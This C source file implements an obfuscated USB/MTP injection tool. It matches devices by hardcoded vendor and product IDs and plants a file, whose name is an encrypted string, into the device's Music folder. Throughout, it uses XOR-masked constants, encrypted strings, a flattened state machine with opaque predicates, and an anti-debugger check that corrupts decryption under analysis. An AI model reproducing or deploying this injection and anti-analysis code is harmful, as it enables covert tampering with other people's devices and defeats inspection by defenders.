#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <time.h>
#include "mtp_impl.h"
#include "obf_data.h"

volatile unsigned int g_garble = 0;

#define DKC (((0x4E21u << 16) ^ 0x39E1u) + 0x0B17u)
#define OXC ((0x2A5Eu << 13) ^ 0x17FDu)
#define EXC ((0x3C19u << 11) ^ 0x2543u)
#define FKC ((0x19Du << 18) ^ 0x4C2Bu)
#define MKC ((0x23D1u << 12) ^ 0x6E5Fu)
#define DVC ((0x5C31u << 9) ^ 0x1A8Eu)

#define PACE 50

static unsigned int DKV[2];
static unsigned int OPKV[7];
static unsigned int RSV[2];
static unsigned int TYPV[3];
static unsigned int EPV[2];
static unsigned int FMTS;
static unsigned int MUSF;
static unsigned int MNW[3];
static unsigned char PAYC;
static unsigned int DEVT[4][2];
static volatile unsigned int g_cinit = 0;

static void cinit(void)
{
    if (g_cinit)
        return;
    g_cinit = 1;
    DKV[0] = 0x2207u ^ DKC;
    DKV[1] = 0x0001u ^ DKC;
    OPKV[0] = 0x1002u ^ OXC;
    OPKV[1] = 0x1003u ^ OXC;
    OPKV[2] = 0x1004u ^ OXC;
    OPKV[3] = 0x100Cu ^ OXC;
    OPKV[4] = 0x100Du ^ OXC;
    OPKV[5] = 0x1007u ^ OXC;
    OPKV[6] = 0x1008u ^ OXC;
    RSV[0] = 0x2001u ^ OXC;
    RSV[1] = 0x201Eu ^ OXC;
    TYPV[0] = 1u ^ OXC;
    TYPV[1] = 2u ^ OXC;
    TYPV[2] = 3u ^ OXC;
    EPV[0] = 0x01u ^ EXC;
    EPV[1] = 0x81u ^ EXC;
    FMTS = 0x3000u ^ FKC;
    MUSF = 0x3001u ^ MKC;
    MNW[0] = 0x0075004Du ^ MKC;
    MNW[1] = 0x00690073u ^ MKC;
    MNW[2] = 0x00000063u ^ MKC;
    PAYC = (unsigned char)(0x0Au ^ 0x5Au);
    DEVT[0][0] = 0x2207u ^ DVC;
    DEVT[0][1] = 0x0001u ^ DVC;
    DEVT[1][0] = 0x18D1u ^ DVC;
    DEVT[1][1] = 0x0001u ^ DVC;
    DEVT[2][0] = 0x18D1u ^ DVC;
    DEVT[2][1] = 0x0011u ^ DVC;
    DEVT[3][0] = 0x3346u ^ DVC;
    DEVT[3][1] = 0x1009u ^ DVC;
}

unsigned int dk(int which) { cinit(); return DKV[which] ^ DKC; }
unsigned int opk(int which) { cinit(); return OPKV[which] ^ OXC; }
unsigned int rsk(int which) { cinit(); return RSV[which] ^ OXC; }
unsigned int typk(int which) { cinit(); return TYPV[which] ^ OXC; }
unsigned int epk(int which) { cinit(); return EPV[which] ^ EXC; }
unsigned int fmtk(void) { cinit(); return FMTS ^ FKC; }
static unsigned int musfk(void) { cinit(); return MUSF ^ MKC; }
static unsigned int mnw(int which) { cinit(); return MNW[which] ^ MKC; }
static unsigned char payc(void) { cinit(); return PAYC ^ 0x5Au; }
#ifndef MOCK
static unsigned int devv(int i, int j) { cinit(); return DEVT[i][j] ^ DVC; }
#endif

static char g_slots[ES_RING][ES_SLOT];
static int g_slot_i = 0;

static void es_dec(int idx, char *buf)
{
    const EsEnt *e = &ES[idx];
    unsigned int s = e->seed ^ (g_garble * 0x9E3779B9u);
    int i;
    memset(buf, 0, ES_SLOT);
    for (i = 0; i < e->len; i++) {
        s = s * 1103515245u + 12345u;
        buf[i] = (char)(e->data[i] ^ (unsigned char)((s >> 16) & 0xFFu));
    }
}

const char *ds(int idx)
{
    char *buf;
    buf = g_slots[g_slot_i];
    g_slot_i = (g_slot_i + 1) % ES_RING;
    es_dec(idx, buf);
    return buf;
}

void p32le(unsigned char *p, unsigned int v)
{
    p[0] = (unsigned char)v;
    p[1] = (unsigned char)(v >> 8);
    p[2] = (unsigned char)(v >> 16);
    p[3] = (unsigned char)(v >> 24);
}

unsigned int g32le(const unsigned char *p)
{
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) |
           ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}

void p16le(unsigned char *p, unsigned int v)
{
    p[0] = (unsigned char)v;
    p[1] = (unsigned char)(v >> 8);
}

unsigned int g16le(const unsigned char *p)
{
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8);
}

static unsigned int opq_mix(void)
{
    volatile unsigned int t = (unsigned int)time(NULL);
    return (t ^ 0x5F3759DFu) + 0x1E3779B9u;
}

static int mtp_write_paced(usbh h, const unsigned char *d, int n, int tmo)
{
    mtp_msleep(PACE);
    if (usb_bulk_write(h, d, n, tmo) != 0)
        return 0;
    mtp_msleep(PACE);
    return 1;
}

static void say_red(const char *txt_)
{
    uprintf("%s%s%s\n", g_red, txt_, g_reset);
    fflush(stdout);
}

static void say_sky(const char *txt_)
{
    uprintf("%s%s%s\n", g_sky, txt_, g_reset);
    fflush(stdout);
}

static int read_resp(usbh h, unsigned char *body, int bodycap, int *bodylen, int tmo)
{
    unsigned char buf[1024];
    int n = usb_bulk_read(h, buf, sizeof(buf), tmo);
    if (n <= 0)
        return -1;
    if (n < 12)
        return 0;
    int ln = (int)g32le(buf);
    unsigned int code = g16le(buf + 6);
    *bodylen = 0;
    if (ln > 12) {
        int bl = ln - 12;
        if (bl > bodycap)
            bl = bodycap;
        if (bl > n - 12)
            bl = n - 12;
        memcpy(body, buf + 12, (size_t)bl);
        *bodylen = bl;
    }
    return (int)code;
}

static int read_array(usbh h, unsigned int *ids, int cap)
{
    unsigned char buf[1024];
    int cnt = 0;
    for (;;) {
        int n = usb_bulk_read(h, buf, sizeof(buf), 5000);
        if (n <= 0)
            return cnt;
        if (n < 12)
            return cnt;
        int ln = (int)g32le(buf);
        unsigned int typ = g16le(buf + 4);
        unsigned int code = g16le(buf + 6);
        int bl = ln > 12 ? ln - 12 : 0;
        if (bl > n - 12)
            bl = n - 12;
        const unsigned char *body = buf + 12;
        if (typ == typk(1)) {
            if (bl >= 4) {
                unsigned int k = g32le(body);
                if (bl >= (int)(4 + k * 4)) {
                    unsigned int i;
                    for (i = 0; i < k && (int)i < cap; i++)
                        ids[cnt++] = g32le(body + 4 + i * 4);
                } else {
                    return 0;
                }
            }
        } else if (typ == typk(2)) {
            if (code != rsk(0))
                return 0;
            return cnt;
        } else {
            return 0;
        }
    }
}

static int read_objinfo(usbh h, unsigned char *data, int cap)
{
    unsigned char buf[1024];
    int n = usb_bulk_read(h, buf, sizeof(buf), 5000);
    unsigned char jb[64];
    int jl = 0;
    if (n <= 0)
        return 0;
    if (n < 12)
        return 0;
    {
        int ln = (int)g32le(buf);
        if (ln > 12) {
            int bl = ln - 12;
            if (bl > cap)
                bl = cap;
            if (bl > n - 12)
                bl = n - 12;
            memcpy(data, buf + 12, (size_t)bl);
            n = bl;
        } else {
            n = 0;
        }
    }
    read_resp(h, jb, (int)sizeof(jb), &jl, 2000);
    return n;
}

static int is_music_obj(const unsigned char *d, int n)
{
    if (n < 65)
        return 0;
    if (d[52] != 6)
        return 0;
    if (g16le(d + 4) != musfk())
        return 0;
    if (g32le(d + 53) != mnw(0))
        return 0;
    if (g32le(d + 57) != mnw(1))
        return 0;
    if (g16le(d + 61) != mnw(2))
        return 0;
    return 1;
}

static int build_dataset(unsigned int sid, unsigned int parent, unsigned int size,
                         const char *name, int namelen, unsigned char *out, int outcap)
{
    unsigned char *p = out;
    int nl = namelen + 1;
    int i;
    if (nl > 255)
        return 0;
    if (52 + 1 + nl * 2 + 3 > outcap)
        return 0;
    p32le(p, sid); p += 4;
    p16le(p, fmtk()); p += 2;
    p16le(p, 0); p += 2;
    p32le(p, size); p += 4;
    p16le(p, 0); p += 2;
    for (i = 0; i < 6; i++) { p32le(p, 0); p += 4; }
    p32le(p, parent); p += 4;
    p16le(p, 0); p += 2;
    p32le(p, 0); p += 4;
    p32le(p, 0); p += 4;
    *p++ = (unsigned char)nl;
    for (i = 0; i < namelen; i++) {
        *p++ = (unsigned char)name[i];
        *p++ = 0;
    }
    *p++ = 0; *p++ = 0;
    *p++ = 0; *p++ = 0; *p++ = 0;
    return (int)(p - out);
}

static void mk_container(unsigned char *p, int total, int kind, unsigned int op, unsigned int tid)
{
    p32le(p, (unsigned int)total);
    p16le(p + 4, typk(kind));
    p16le(p + 6, op);
    p32le(p + 8, tid);
}

int mtp_stage(void)
{
    anti_debug_check();
    void *dev = NULL;
    usbh h = NULL;
    int result = 0;
    unsigned int tid = 1;
    unsigned int sid = 0;
    unsigned int oh = 0;
    unsigned int paylen = 0;
    unsigned char pkt[64];
    unsigned char dpkt[640];
    unsigned char info[600];
    unsigned char body[1024];
    int bodylen = 0;
    int infolen = 0, pktlen = 0, dlen = 0;
    unsigned int ids[64];
    unsigned int hnd[32];
    int hn = 0;
    unsigned int parents[4];
    int pn = 0, pi = 0;
    int chip = 0, prof = -1;
    int done = 0;
    int st;

    if (usb_bus_open() != 0) {
        say_red(txt(T_BUS_FAIL));
        return 0;
    }

    enum {
        S_FIND = 0x2C7Au, S_OPEN = 0x1B9Eu, S_CLAIM = 0x3F21u, S_CLEAR = 0x5E08u,
        S_OPENW = 0x273Du, S_RETRY = 0x48B1u, S_OPENR = 0x6A4Fu, S_STOW = 0x79C2u,
        S_STOR = 0x102Eu, S_CHIP = 0x0B57u, S_MUSW = 0x39D4u, S_MUSL = 0x41E7u,
        S_MUSI = 0x52F8u, S_MUSR = 0x63A9u, S_PARD = 0x74E2u, S_INF_B = 0x31C8u,
        S_INF_C = 0x44A6u, S_INF_D = 0x4BB0u, S_INF_R = 0x5813u, S_HND = 0x6EF9u,
        S_OBJ_C = 0x1D6Bu, S_OBJ_D = 0x2F84u, S_OBJ_R = 0x3A17u, S_INF_N = 0x0841u,
        S_CLOSE = 0x4C25u, S_ROK = 0x5D93u, S_END = 0x6048u
    };
    st = S_FIND;

    for (;;) {
        if (opq_mix() == 0x1E3779B9u)
            st = S_END;
        switch (st) {
        case S_FIND: {
            prof = -1;
            dev = usb_first_match(&prof);
            if (dev == NULL) {
                say_red(txt(T_NO_DEVICE));
                result = 0;
                st = S_END;
            } else {
                chip = (prof == 0) ? 0 : 1;
                {
                    char line[160];
                    snprintf(line, (size_t)sizeof(line), "%s%s", txt(T_MATCHED),
                             txt(prof == 0 ? T_LBL_RK :
                                 (prof == 1 ? T_LBL_CVI :
                                  (prof == 2 ? T_LBL_CVI_ADB : T_LBL_CVG))));
                    say_sky(line);
                }
                st = S_OPEN;
            }
            break;
        }
        case S_OPEN: {
            h = usb_dev_open(dev);
            if (h == NULL) {
                uprintf("%s%s%s%s\n", g_red, txt(T_EXC), txt(T_ERR_OPEN), g_reset);
                fflush(stdout);
                result = 0;
                st = S_END;
            } else {
                st = S_CLAIM;
            }
            break;
        }
        case S_CLAIM: {
            if (usb_claim0(h) < 0) {
                usb_detach0(h);
                if (usb_claim0(h) < 0) {
                    say_red(txt(T_CLAIM_FAIL));
                    result = 0;
                    st = S_END;
                } else {
                    st = S_CLEAR;
                }
            } else {
                st = S_CLEAR;
            }
            break;
        }
        case S_CLEAR: {
            mtp_msleep(PACE);
            usb_clear_halt_ep(h, (int)epk(0));
            usb_clear_halt_ep(h, (int)epk(1));
            tid = 1;
            pktlen = 16;
            mk_container(pkt, 16, 0, opk(0), tid);
            p32le(pkt + 12, 1);
            st = S_OPENW;
            break;
        }
        case S_OPENW: {
            if (mtp_write_paced(h, pkt, pktlen, 5000)) {
                st = S_OPENR;
            } else {
                st = S_RETRY;
            }
            break;
        }
        case S_RETRY: {
            usb_clear_halt_ep(h, (int)epk(0));
            usb_clear_halt_ep(h, (int)epk(1));
            if (!mtp_write_paced(h, pkt, pktlen, 5000)) {
                char line[256];
                snprintf(line, (size_t)sizeof(line), txt(T_OPEN_WRITE_FAIL), txt(T_ERR_BULK));
                say_red(line);
                result = 0;
                st = S_END;
            } else {
                st = S_OPENR;
            }
            break;
        }
        case S_OPENR: {
            int code = read_resp(h, body, (int)sizeof(body), &bodylen, 10000);
            if (code != (int)rsk(0) && code != (int)rsk(1)) {
                say_red(txt(T_OPEN_SESSION_FAIL));
                result = 0;
                st = S_END;
            } else {
                tid += 1;
                pktlen = 12;
                mk_container(pkt, 12, 0, opk(2), tid);
                st = S_STOW;
            }
            break;
        }
        case S_STOW: {
            if (!mtp_write_paced(h, pkt, pktlen, 5000)) {
                say_red(txt(T_INJECT_FAIL));
                result = 0;
                st = S_END;
            } else {
                st = S_STOR;
            }
            break;
        }
        case S_STOR: {
            int idn = read_array(h, ids, 64);
            if (idn <= 0) {
                say_red(txt(T_INJECT_FAIL));
                result = 0;
                st = S_END;
            } else {
                sid = ids[0];
                st = S_CHIP;
            }
            break;
        }
        case S_CHIP: {
            paylen = (chip == 0) ? 0 : 1;
            parents[0] = 1;
            pn = 1;
            pi = 0;
            done = 0;
            oh = 0;
            if (chip == 0)
                st = S_INF_B;
            else
                st = S_MUSW;
            break;
        }
        case S_MUSW: {
            tid += 1;
            pktlen = 24;
            mk_container(pkt, 24, 0, opk(5), tid);
            p32le(pkt + 12, sid);
            p32le(pkt + 16, 0);
            p32le(pkt + 20, 0);
            st = S_MUSL;
            break;
        }
        case S_MUSL: {
            if (mtp_write_paced(h, pkt, pktlen, 5000)) {
                hn = read_array(h, hnd, 32);
            } else {
                hn = 0;
            }
            pi = 0;
            if (hn <= 0) {
                oh = 0;
                st = S_PARD;
            } else {
                st = S_MUSI;
            }
            break;
        }
        case S_MUSI: {
            if (pi >= hn) {
                oh = 0;
                st = S_PARD;
            } else {
                tid += 1;
                pktlen = 16;
                mk_container(pkt, 16, 0, opk(6), tid);
                p32le(pkt + 12, hnd[pi]);
                st = S_MUSR;
            }
            break;
        }
        case S_MUSR: {
            unsigned char od[128];
            int on;
            if (mtp_write_paced(h, pkt, pktlen, 5000)) {
                on = read_objinfo(h, od, (int)sizeof(od));
            } else {
                on = 0;
            }
            if (on > 0 && is_music_obj(od, on)) {
                oh = hnd[pi];
                say_sky(txt(T_MUSIC_OK));
                st = S_PARD;
            } else {
                pi += 1;
                if (pi >= hn) {
                    oh = 0;
                    st = S_PARD;
                } else {
                    st = S_MUSI;
                }
            }
            break;
        }
        case S_PARD: {
            if (oh != 0) {
                parents[0] = oh;
                pn = 1;
            } else {
                parents[0] = 1;
                pn = 1;
                say_sky(txt(T_MUSIC_FALLBACK));
            }
            pi = 0;
            if (chip == 0) {
                st = S_INF_B;
            } else {
                int k, dup;
                unsigned int fbs[2];
                fbs[0] = 1;
                fbs[1] = 0;
                for (k = 0; k < 2 && pn < 4; k++) {
                    int j;
                    dup = 0;
                    for (j = 0; j < pn; j++) {
                        if (parents[j] == fbs[k]) {
                            dup = 1;
                            break;
                        }
                    }
                    if (!dup)
                        parents[pn++] = fbs[k];
                }
                st = S_INF_B;
            }
            break;
        }
        case S_INF_B: {
            if (pi >= pn) {
                st = S_CLOSE;
            } else {
                const char *target = ds(ES_S_TARGET);
                int tl = 0;
                while (target[tl])
                    tl++;
                infolen = build_dataset(sid, parents[pi], paylen, target, tl,
                                        info, (int)sizeof(info));
                if (infolen <= 0) {
                    pi += 1;
                    st = S_INF_B;
                } else {
                    tid += 1;
                    pktlen = 20;
                    mk_container(pkt, 20, 0, opk(3), tid);
                    p32le(pkt + 12, sid);
                    p32le(pkt + 16, parents[pi]);
                    st = S_INF_C;
                }
            }
            break;
        }
        case S_INF_C: {
            if (!mtp_write_paced(h, pkt, pktlen, 5000)) {
                char line[256];
                snprintf(line, (size_t)sizeof(line), txt(T_FMT_FAIL_P), parents[pi]);
                say_red(line);
                st = S_INF_N;
            } else {
                dlen = 12 + infolen;
                mk_container(dpkt, dlen, 1, opk(3), tid);
                memcpy(dpkt + 12, info, (size_t)infolen);
                st = S_INF_D;
            }
            break;
        }
        case S_INF_D: {
            if (!mtp_write_paced(h, dpkt, dlen, 5000)) {
                char line[256];
                snprintf(line, (size_t)sizeof(line), txt(T_FMT_FAIL_P), parents[pi]);
                say_red(line);
                st = S_INF_N;
            } else {
                st = S_INF_R;
            }
            break;
        }
        case S_INF_R: {
            int code = read_resp(h, body, (int)sizeof(body), &bodylen, 10000);
            if (code != (int)rsk(0)) {
                char line[256];
                snprintf(line, (size_t)sizeof(line), txt(T_FMT_FAIL_PC),
                         parents[pi], (unsigned int)code & 0xFFFFu);
                say_red(line);
                st = S_INF_N;
            } else {
                oh = 0;
                if (bodylen >= 12)
                    oh = g32le(body + 8);
                st = S_HND;
            }
            break;
        }
        case S_HND: {
            if (oh == 0) {
                say_red(txt(T_FMT_BAD_HANDLE));
                st = S_INF_N;
            } else {
                tid += 1;
                pktlen = 16;
                mk_container(pkt, 16, 0, opk(4), tid);
                p32le(pkt + 12, oh);
                st = S_OBJ_C;
            }
            break;
        }
        case S_OBJ_C: {
            if (!mtp_write_paced(h, pkt, pktlen, 5000)) {
                say_red(txt(T_INJECT_FAIL));
                st = S_INF_N;
            } else {
                dlen = 12 + (int)paylen;
                mk_container(dpkt, dlen, 1, opk(4), tid);
                if (paylen > 0)
                    dpkt[12] = payc();
                st = S_OBJ_D;
            }
            break;
        }
        case S_OBJ_D: {
            if (!mtp_write_paced(h, dpkt, dlen, 5000)) {
                say_red(txt(T_INJECT_FAIL));
                st = S_INF_N;
            } else {
                st = S_OBJ_R;
            }
            break;
        }
        case S_OBJ_R: {
            int code = read_resp(h, body, (int)sizeof(body), &bodylen, 10000);
            if (code != (int)rsk(0)) {
                char line[256];
                snprintf(line, (size_t)sizeof(line), txt(T_FMT_FAIL_C),
                         (unsigned int)code & 0xFFFFu);
                say_red(line);
                st = S_INF_N;
            } else {
                done = 1;
                st = S_CLOSE;
            }
            break;
        }
        case S_INF_N: {
            pi += 1;
            st = S_INF_B;
            break;
        }
        case S_CLOSE: {
            tid += 1;
            pktlen = 12;
            mk_container(pkt, 12, 0, opk(1), tid);
            mtp_msleep(PACE);
            usb_bulk_write(h, pkt, pktlen, 2000);
            usb_bulk_read(h, body, (int)sizeof(body), 2000);
            st = S_ROK;
            break;
        }
        case S_ROK: {
            if (done) {
                uprintf("%s%s%s\n", g_green, txt(T_INJECT_OK), g_reset);
                fflush(stdout);
                result = 1;
            } else {
                uprintf("%s%s%s\n", g_red, txt(T_INJECT_FAIL), g_reset);
                fflush(stdout);
                result = 0;
            }
            st = S_END;
            break;
        }
        case S_END: {
            if (h != NULL)
                usb_dev_close(h);
            usb_bus_close();
            return result;
        }
        default:
            st = S_FIND;
            break;
        }
    }
}

#ifndef MOCK

typedef int (*pf_init)(void **);
typedef long long (*pf_devlist)(void *, void ***);
typedef void (*pf_freelist)(void **, int);
typedef int (*pf_getdesc)(void *, unsigned char *);
typedef int (*pf_open)(void *, void **);
typedef void (*pf_close)(void *);
typedef int (*pf_claim)(void *, int);
typedef int (*pf_detach)(void *, int);
typedef int (*pf_clearhalt)(void *, unsigned char);
typedef int (*pf_bulk)(void *, unsigned char, unsigned char *, int, int *, unsigned int);
typedef void (*pf_exit)(void *);

static void *g_lh = NULL;
static void *g_lctx = NULL;
static void **g_llist = NULL;
static pf_init pf_init_;
static pf_devlist pf_devlist_;
static pf_freelist pf_freelist_;
static pf_getdesc pf_getdesc_;
static pf_open pf_open_;
static pf_close pf_close_;
static pf_claim pf_claim_;
static pf_detach pf_detach_;
static pf_clearhalt pf_clearhalt_;
static pf_bulk pf_bulk_;
static pf_exit pf_exit_;

int usb_bus_open(void)
{
    char dir[1024];
    char path[1200];
    if (g_lh == NULL) {
        if (script_dir_get(dir, (int)sizeof(dir))) {
            path_join(path, (int)sizeof(path), dir, ds(ES_S_USB_DLL));
            g_lh = (void *)LoadLibraryA(path);
        }
        if (g_lh == NULL)
            g_lh = (void *)LoadLibraryA(ds(ES_S_USB_DLL));
        if (g_lh == NULL)
            return -1;
    }
    pf_init_ = (pf_init)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_INIT));
    pf_devlist_ = (pf_devlist)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_GETLIST));
    pf_freelist_ = (pf_freelist)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_FREELIST));
    pf_getdesc_ = (pf_getdesc)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_GETDESC));
    pf_open_ = (pf_open)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_OPEN));
    pf_close_ = (pf_close)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_CLOSE));
    pf_claim_ = (pf_claim)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_CLAIM));
    pf_detach_ = (pf_detach)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_DETACH));
    pf_clearhalt_ = (pf_clearhalt)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_CLEARHALT));
    pf_bulk_ = (pf_bulk)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_BULK));
    pf_exit_ = (pf_exit)GetProcAddress((HMODULE)g_lh, ds(ES_S_USB_F_EXIT));
    if (pf_init_ == NULL || pf_devlist_ == NULL || pf_freelist_ == NULL ||
        pf_getdesc_ == NULL || pf_open_ == NULL || pf_close_ == NULL ||
        pf_claim_ == NULL || pf_detach_ == NULL || pf_clearhalt_ == NULL ||
        pf_bulk_ == NULL || pf_exit_ == NULL)
        return -1;
    if (pf_init_(&g_lctx) != 0)
        return -1;
    if (pf_devlist_(g_lctx, &g_llist) < 0) {
        pf_exit_(g_lctx);
        g_lctx = NULL;
        return -1;
    }
    return 0;
}

void usb_bus_close(void)
{
    if (g_llist != NULL) {
        pf_freelist_(g_llist, 1);
        g_llist = NULL;
    }
    if (g_lctx != NULL) {
        pf_exit_(g_lctx);
        g_lctx = NULL;
    }
}

void *usb_first_match(int *prof)
{
    int i, j;
    if (g_llist == NULL)
        return NULL;
    for (i = 0; g_llist[i] != NULL; i++) {
        unsigned char db[18];
        if (pf_getdesc_(g_llist[i], db) != 0)
            continue;
        for (j = 0; j < 4; j++) {
            if (g16le(db + 8) == devv(j, 0) && g16le(db + 10) == devv(j, 1)) {
                *prof = j;
                return g_llist[i];
            }
        }
    }
    return NULL;
}

usbh usb_dev_open(void *dev)
{
    void *h = NULL;
    if (pf_open_(dev, &h) != 0)
        return NULL;
    return (usbh)h;
}

int usb_claim0(usbh h)
{
    return pf_claim_(h, 0);
}

int usb_detach0(usbh h)
{
    pf_detach_(h, 0);
    return 0;
}

int usb_clear_halt_ep(usbh h, int ep)
{
    pf_clearhalt_(h, (unsigned char)ep);
    return 0;
}

int usb_bulk_write(usbh h, const unsigned char *d, int n, int tmo)
{
    int sent = 0;
    if (pf_bulk_(h, (unsigned char)epk(0), (unsigned char *)d, n, &sent, (unsigned int)tmo) != 0)
        return -1;
    return 0;
}

int usb_bulk_read(usbh h, unsigned char *b, int cap, int tmo)
{
    int got = 0;
    if (pf_bulk_(h, (unsigned char)epk(1), b, cap, &got, (unsigned int)tmo) != 0)
        return -1;
    return got;
}

void usb_dev_close(usbh h)
{
    if (h != NULL)
        pf_close_(h);
}

void mtp_msleep(int ms)
{
    Sleep((DWORD)ms);
}

void anti_debug_check(void)
{
    if (IsDebuggerPresent())
        g_garble = 1;
    {
        BOOL b = FALSE;
        if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &b) && b)
            g_garble = 1;
    }
}

#endif

#ifdef MOCK
unsigned int g_pace_count = 0;
void anti_debug_check(void) {}
void mtp_msleep(int ms)
{
    struct timespec ts;
    if (ms == PACE)
        g_pace_count++;
    ts.tv_sec = ms / 1000;
    ts.tv_nsec = (long)(ms % 1000) * 1000000L;
    nanosleep(&ts, NULL);
}
#endif
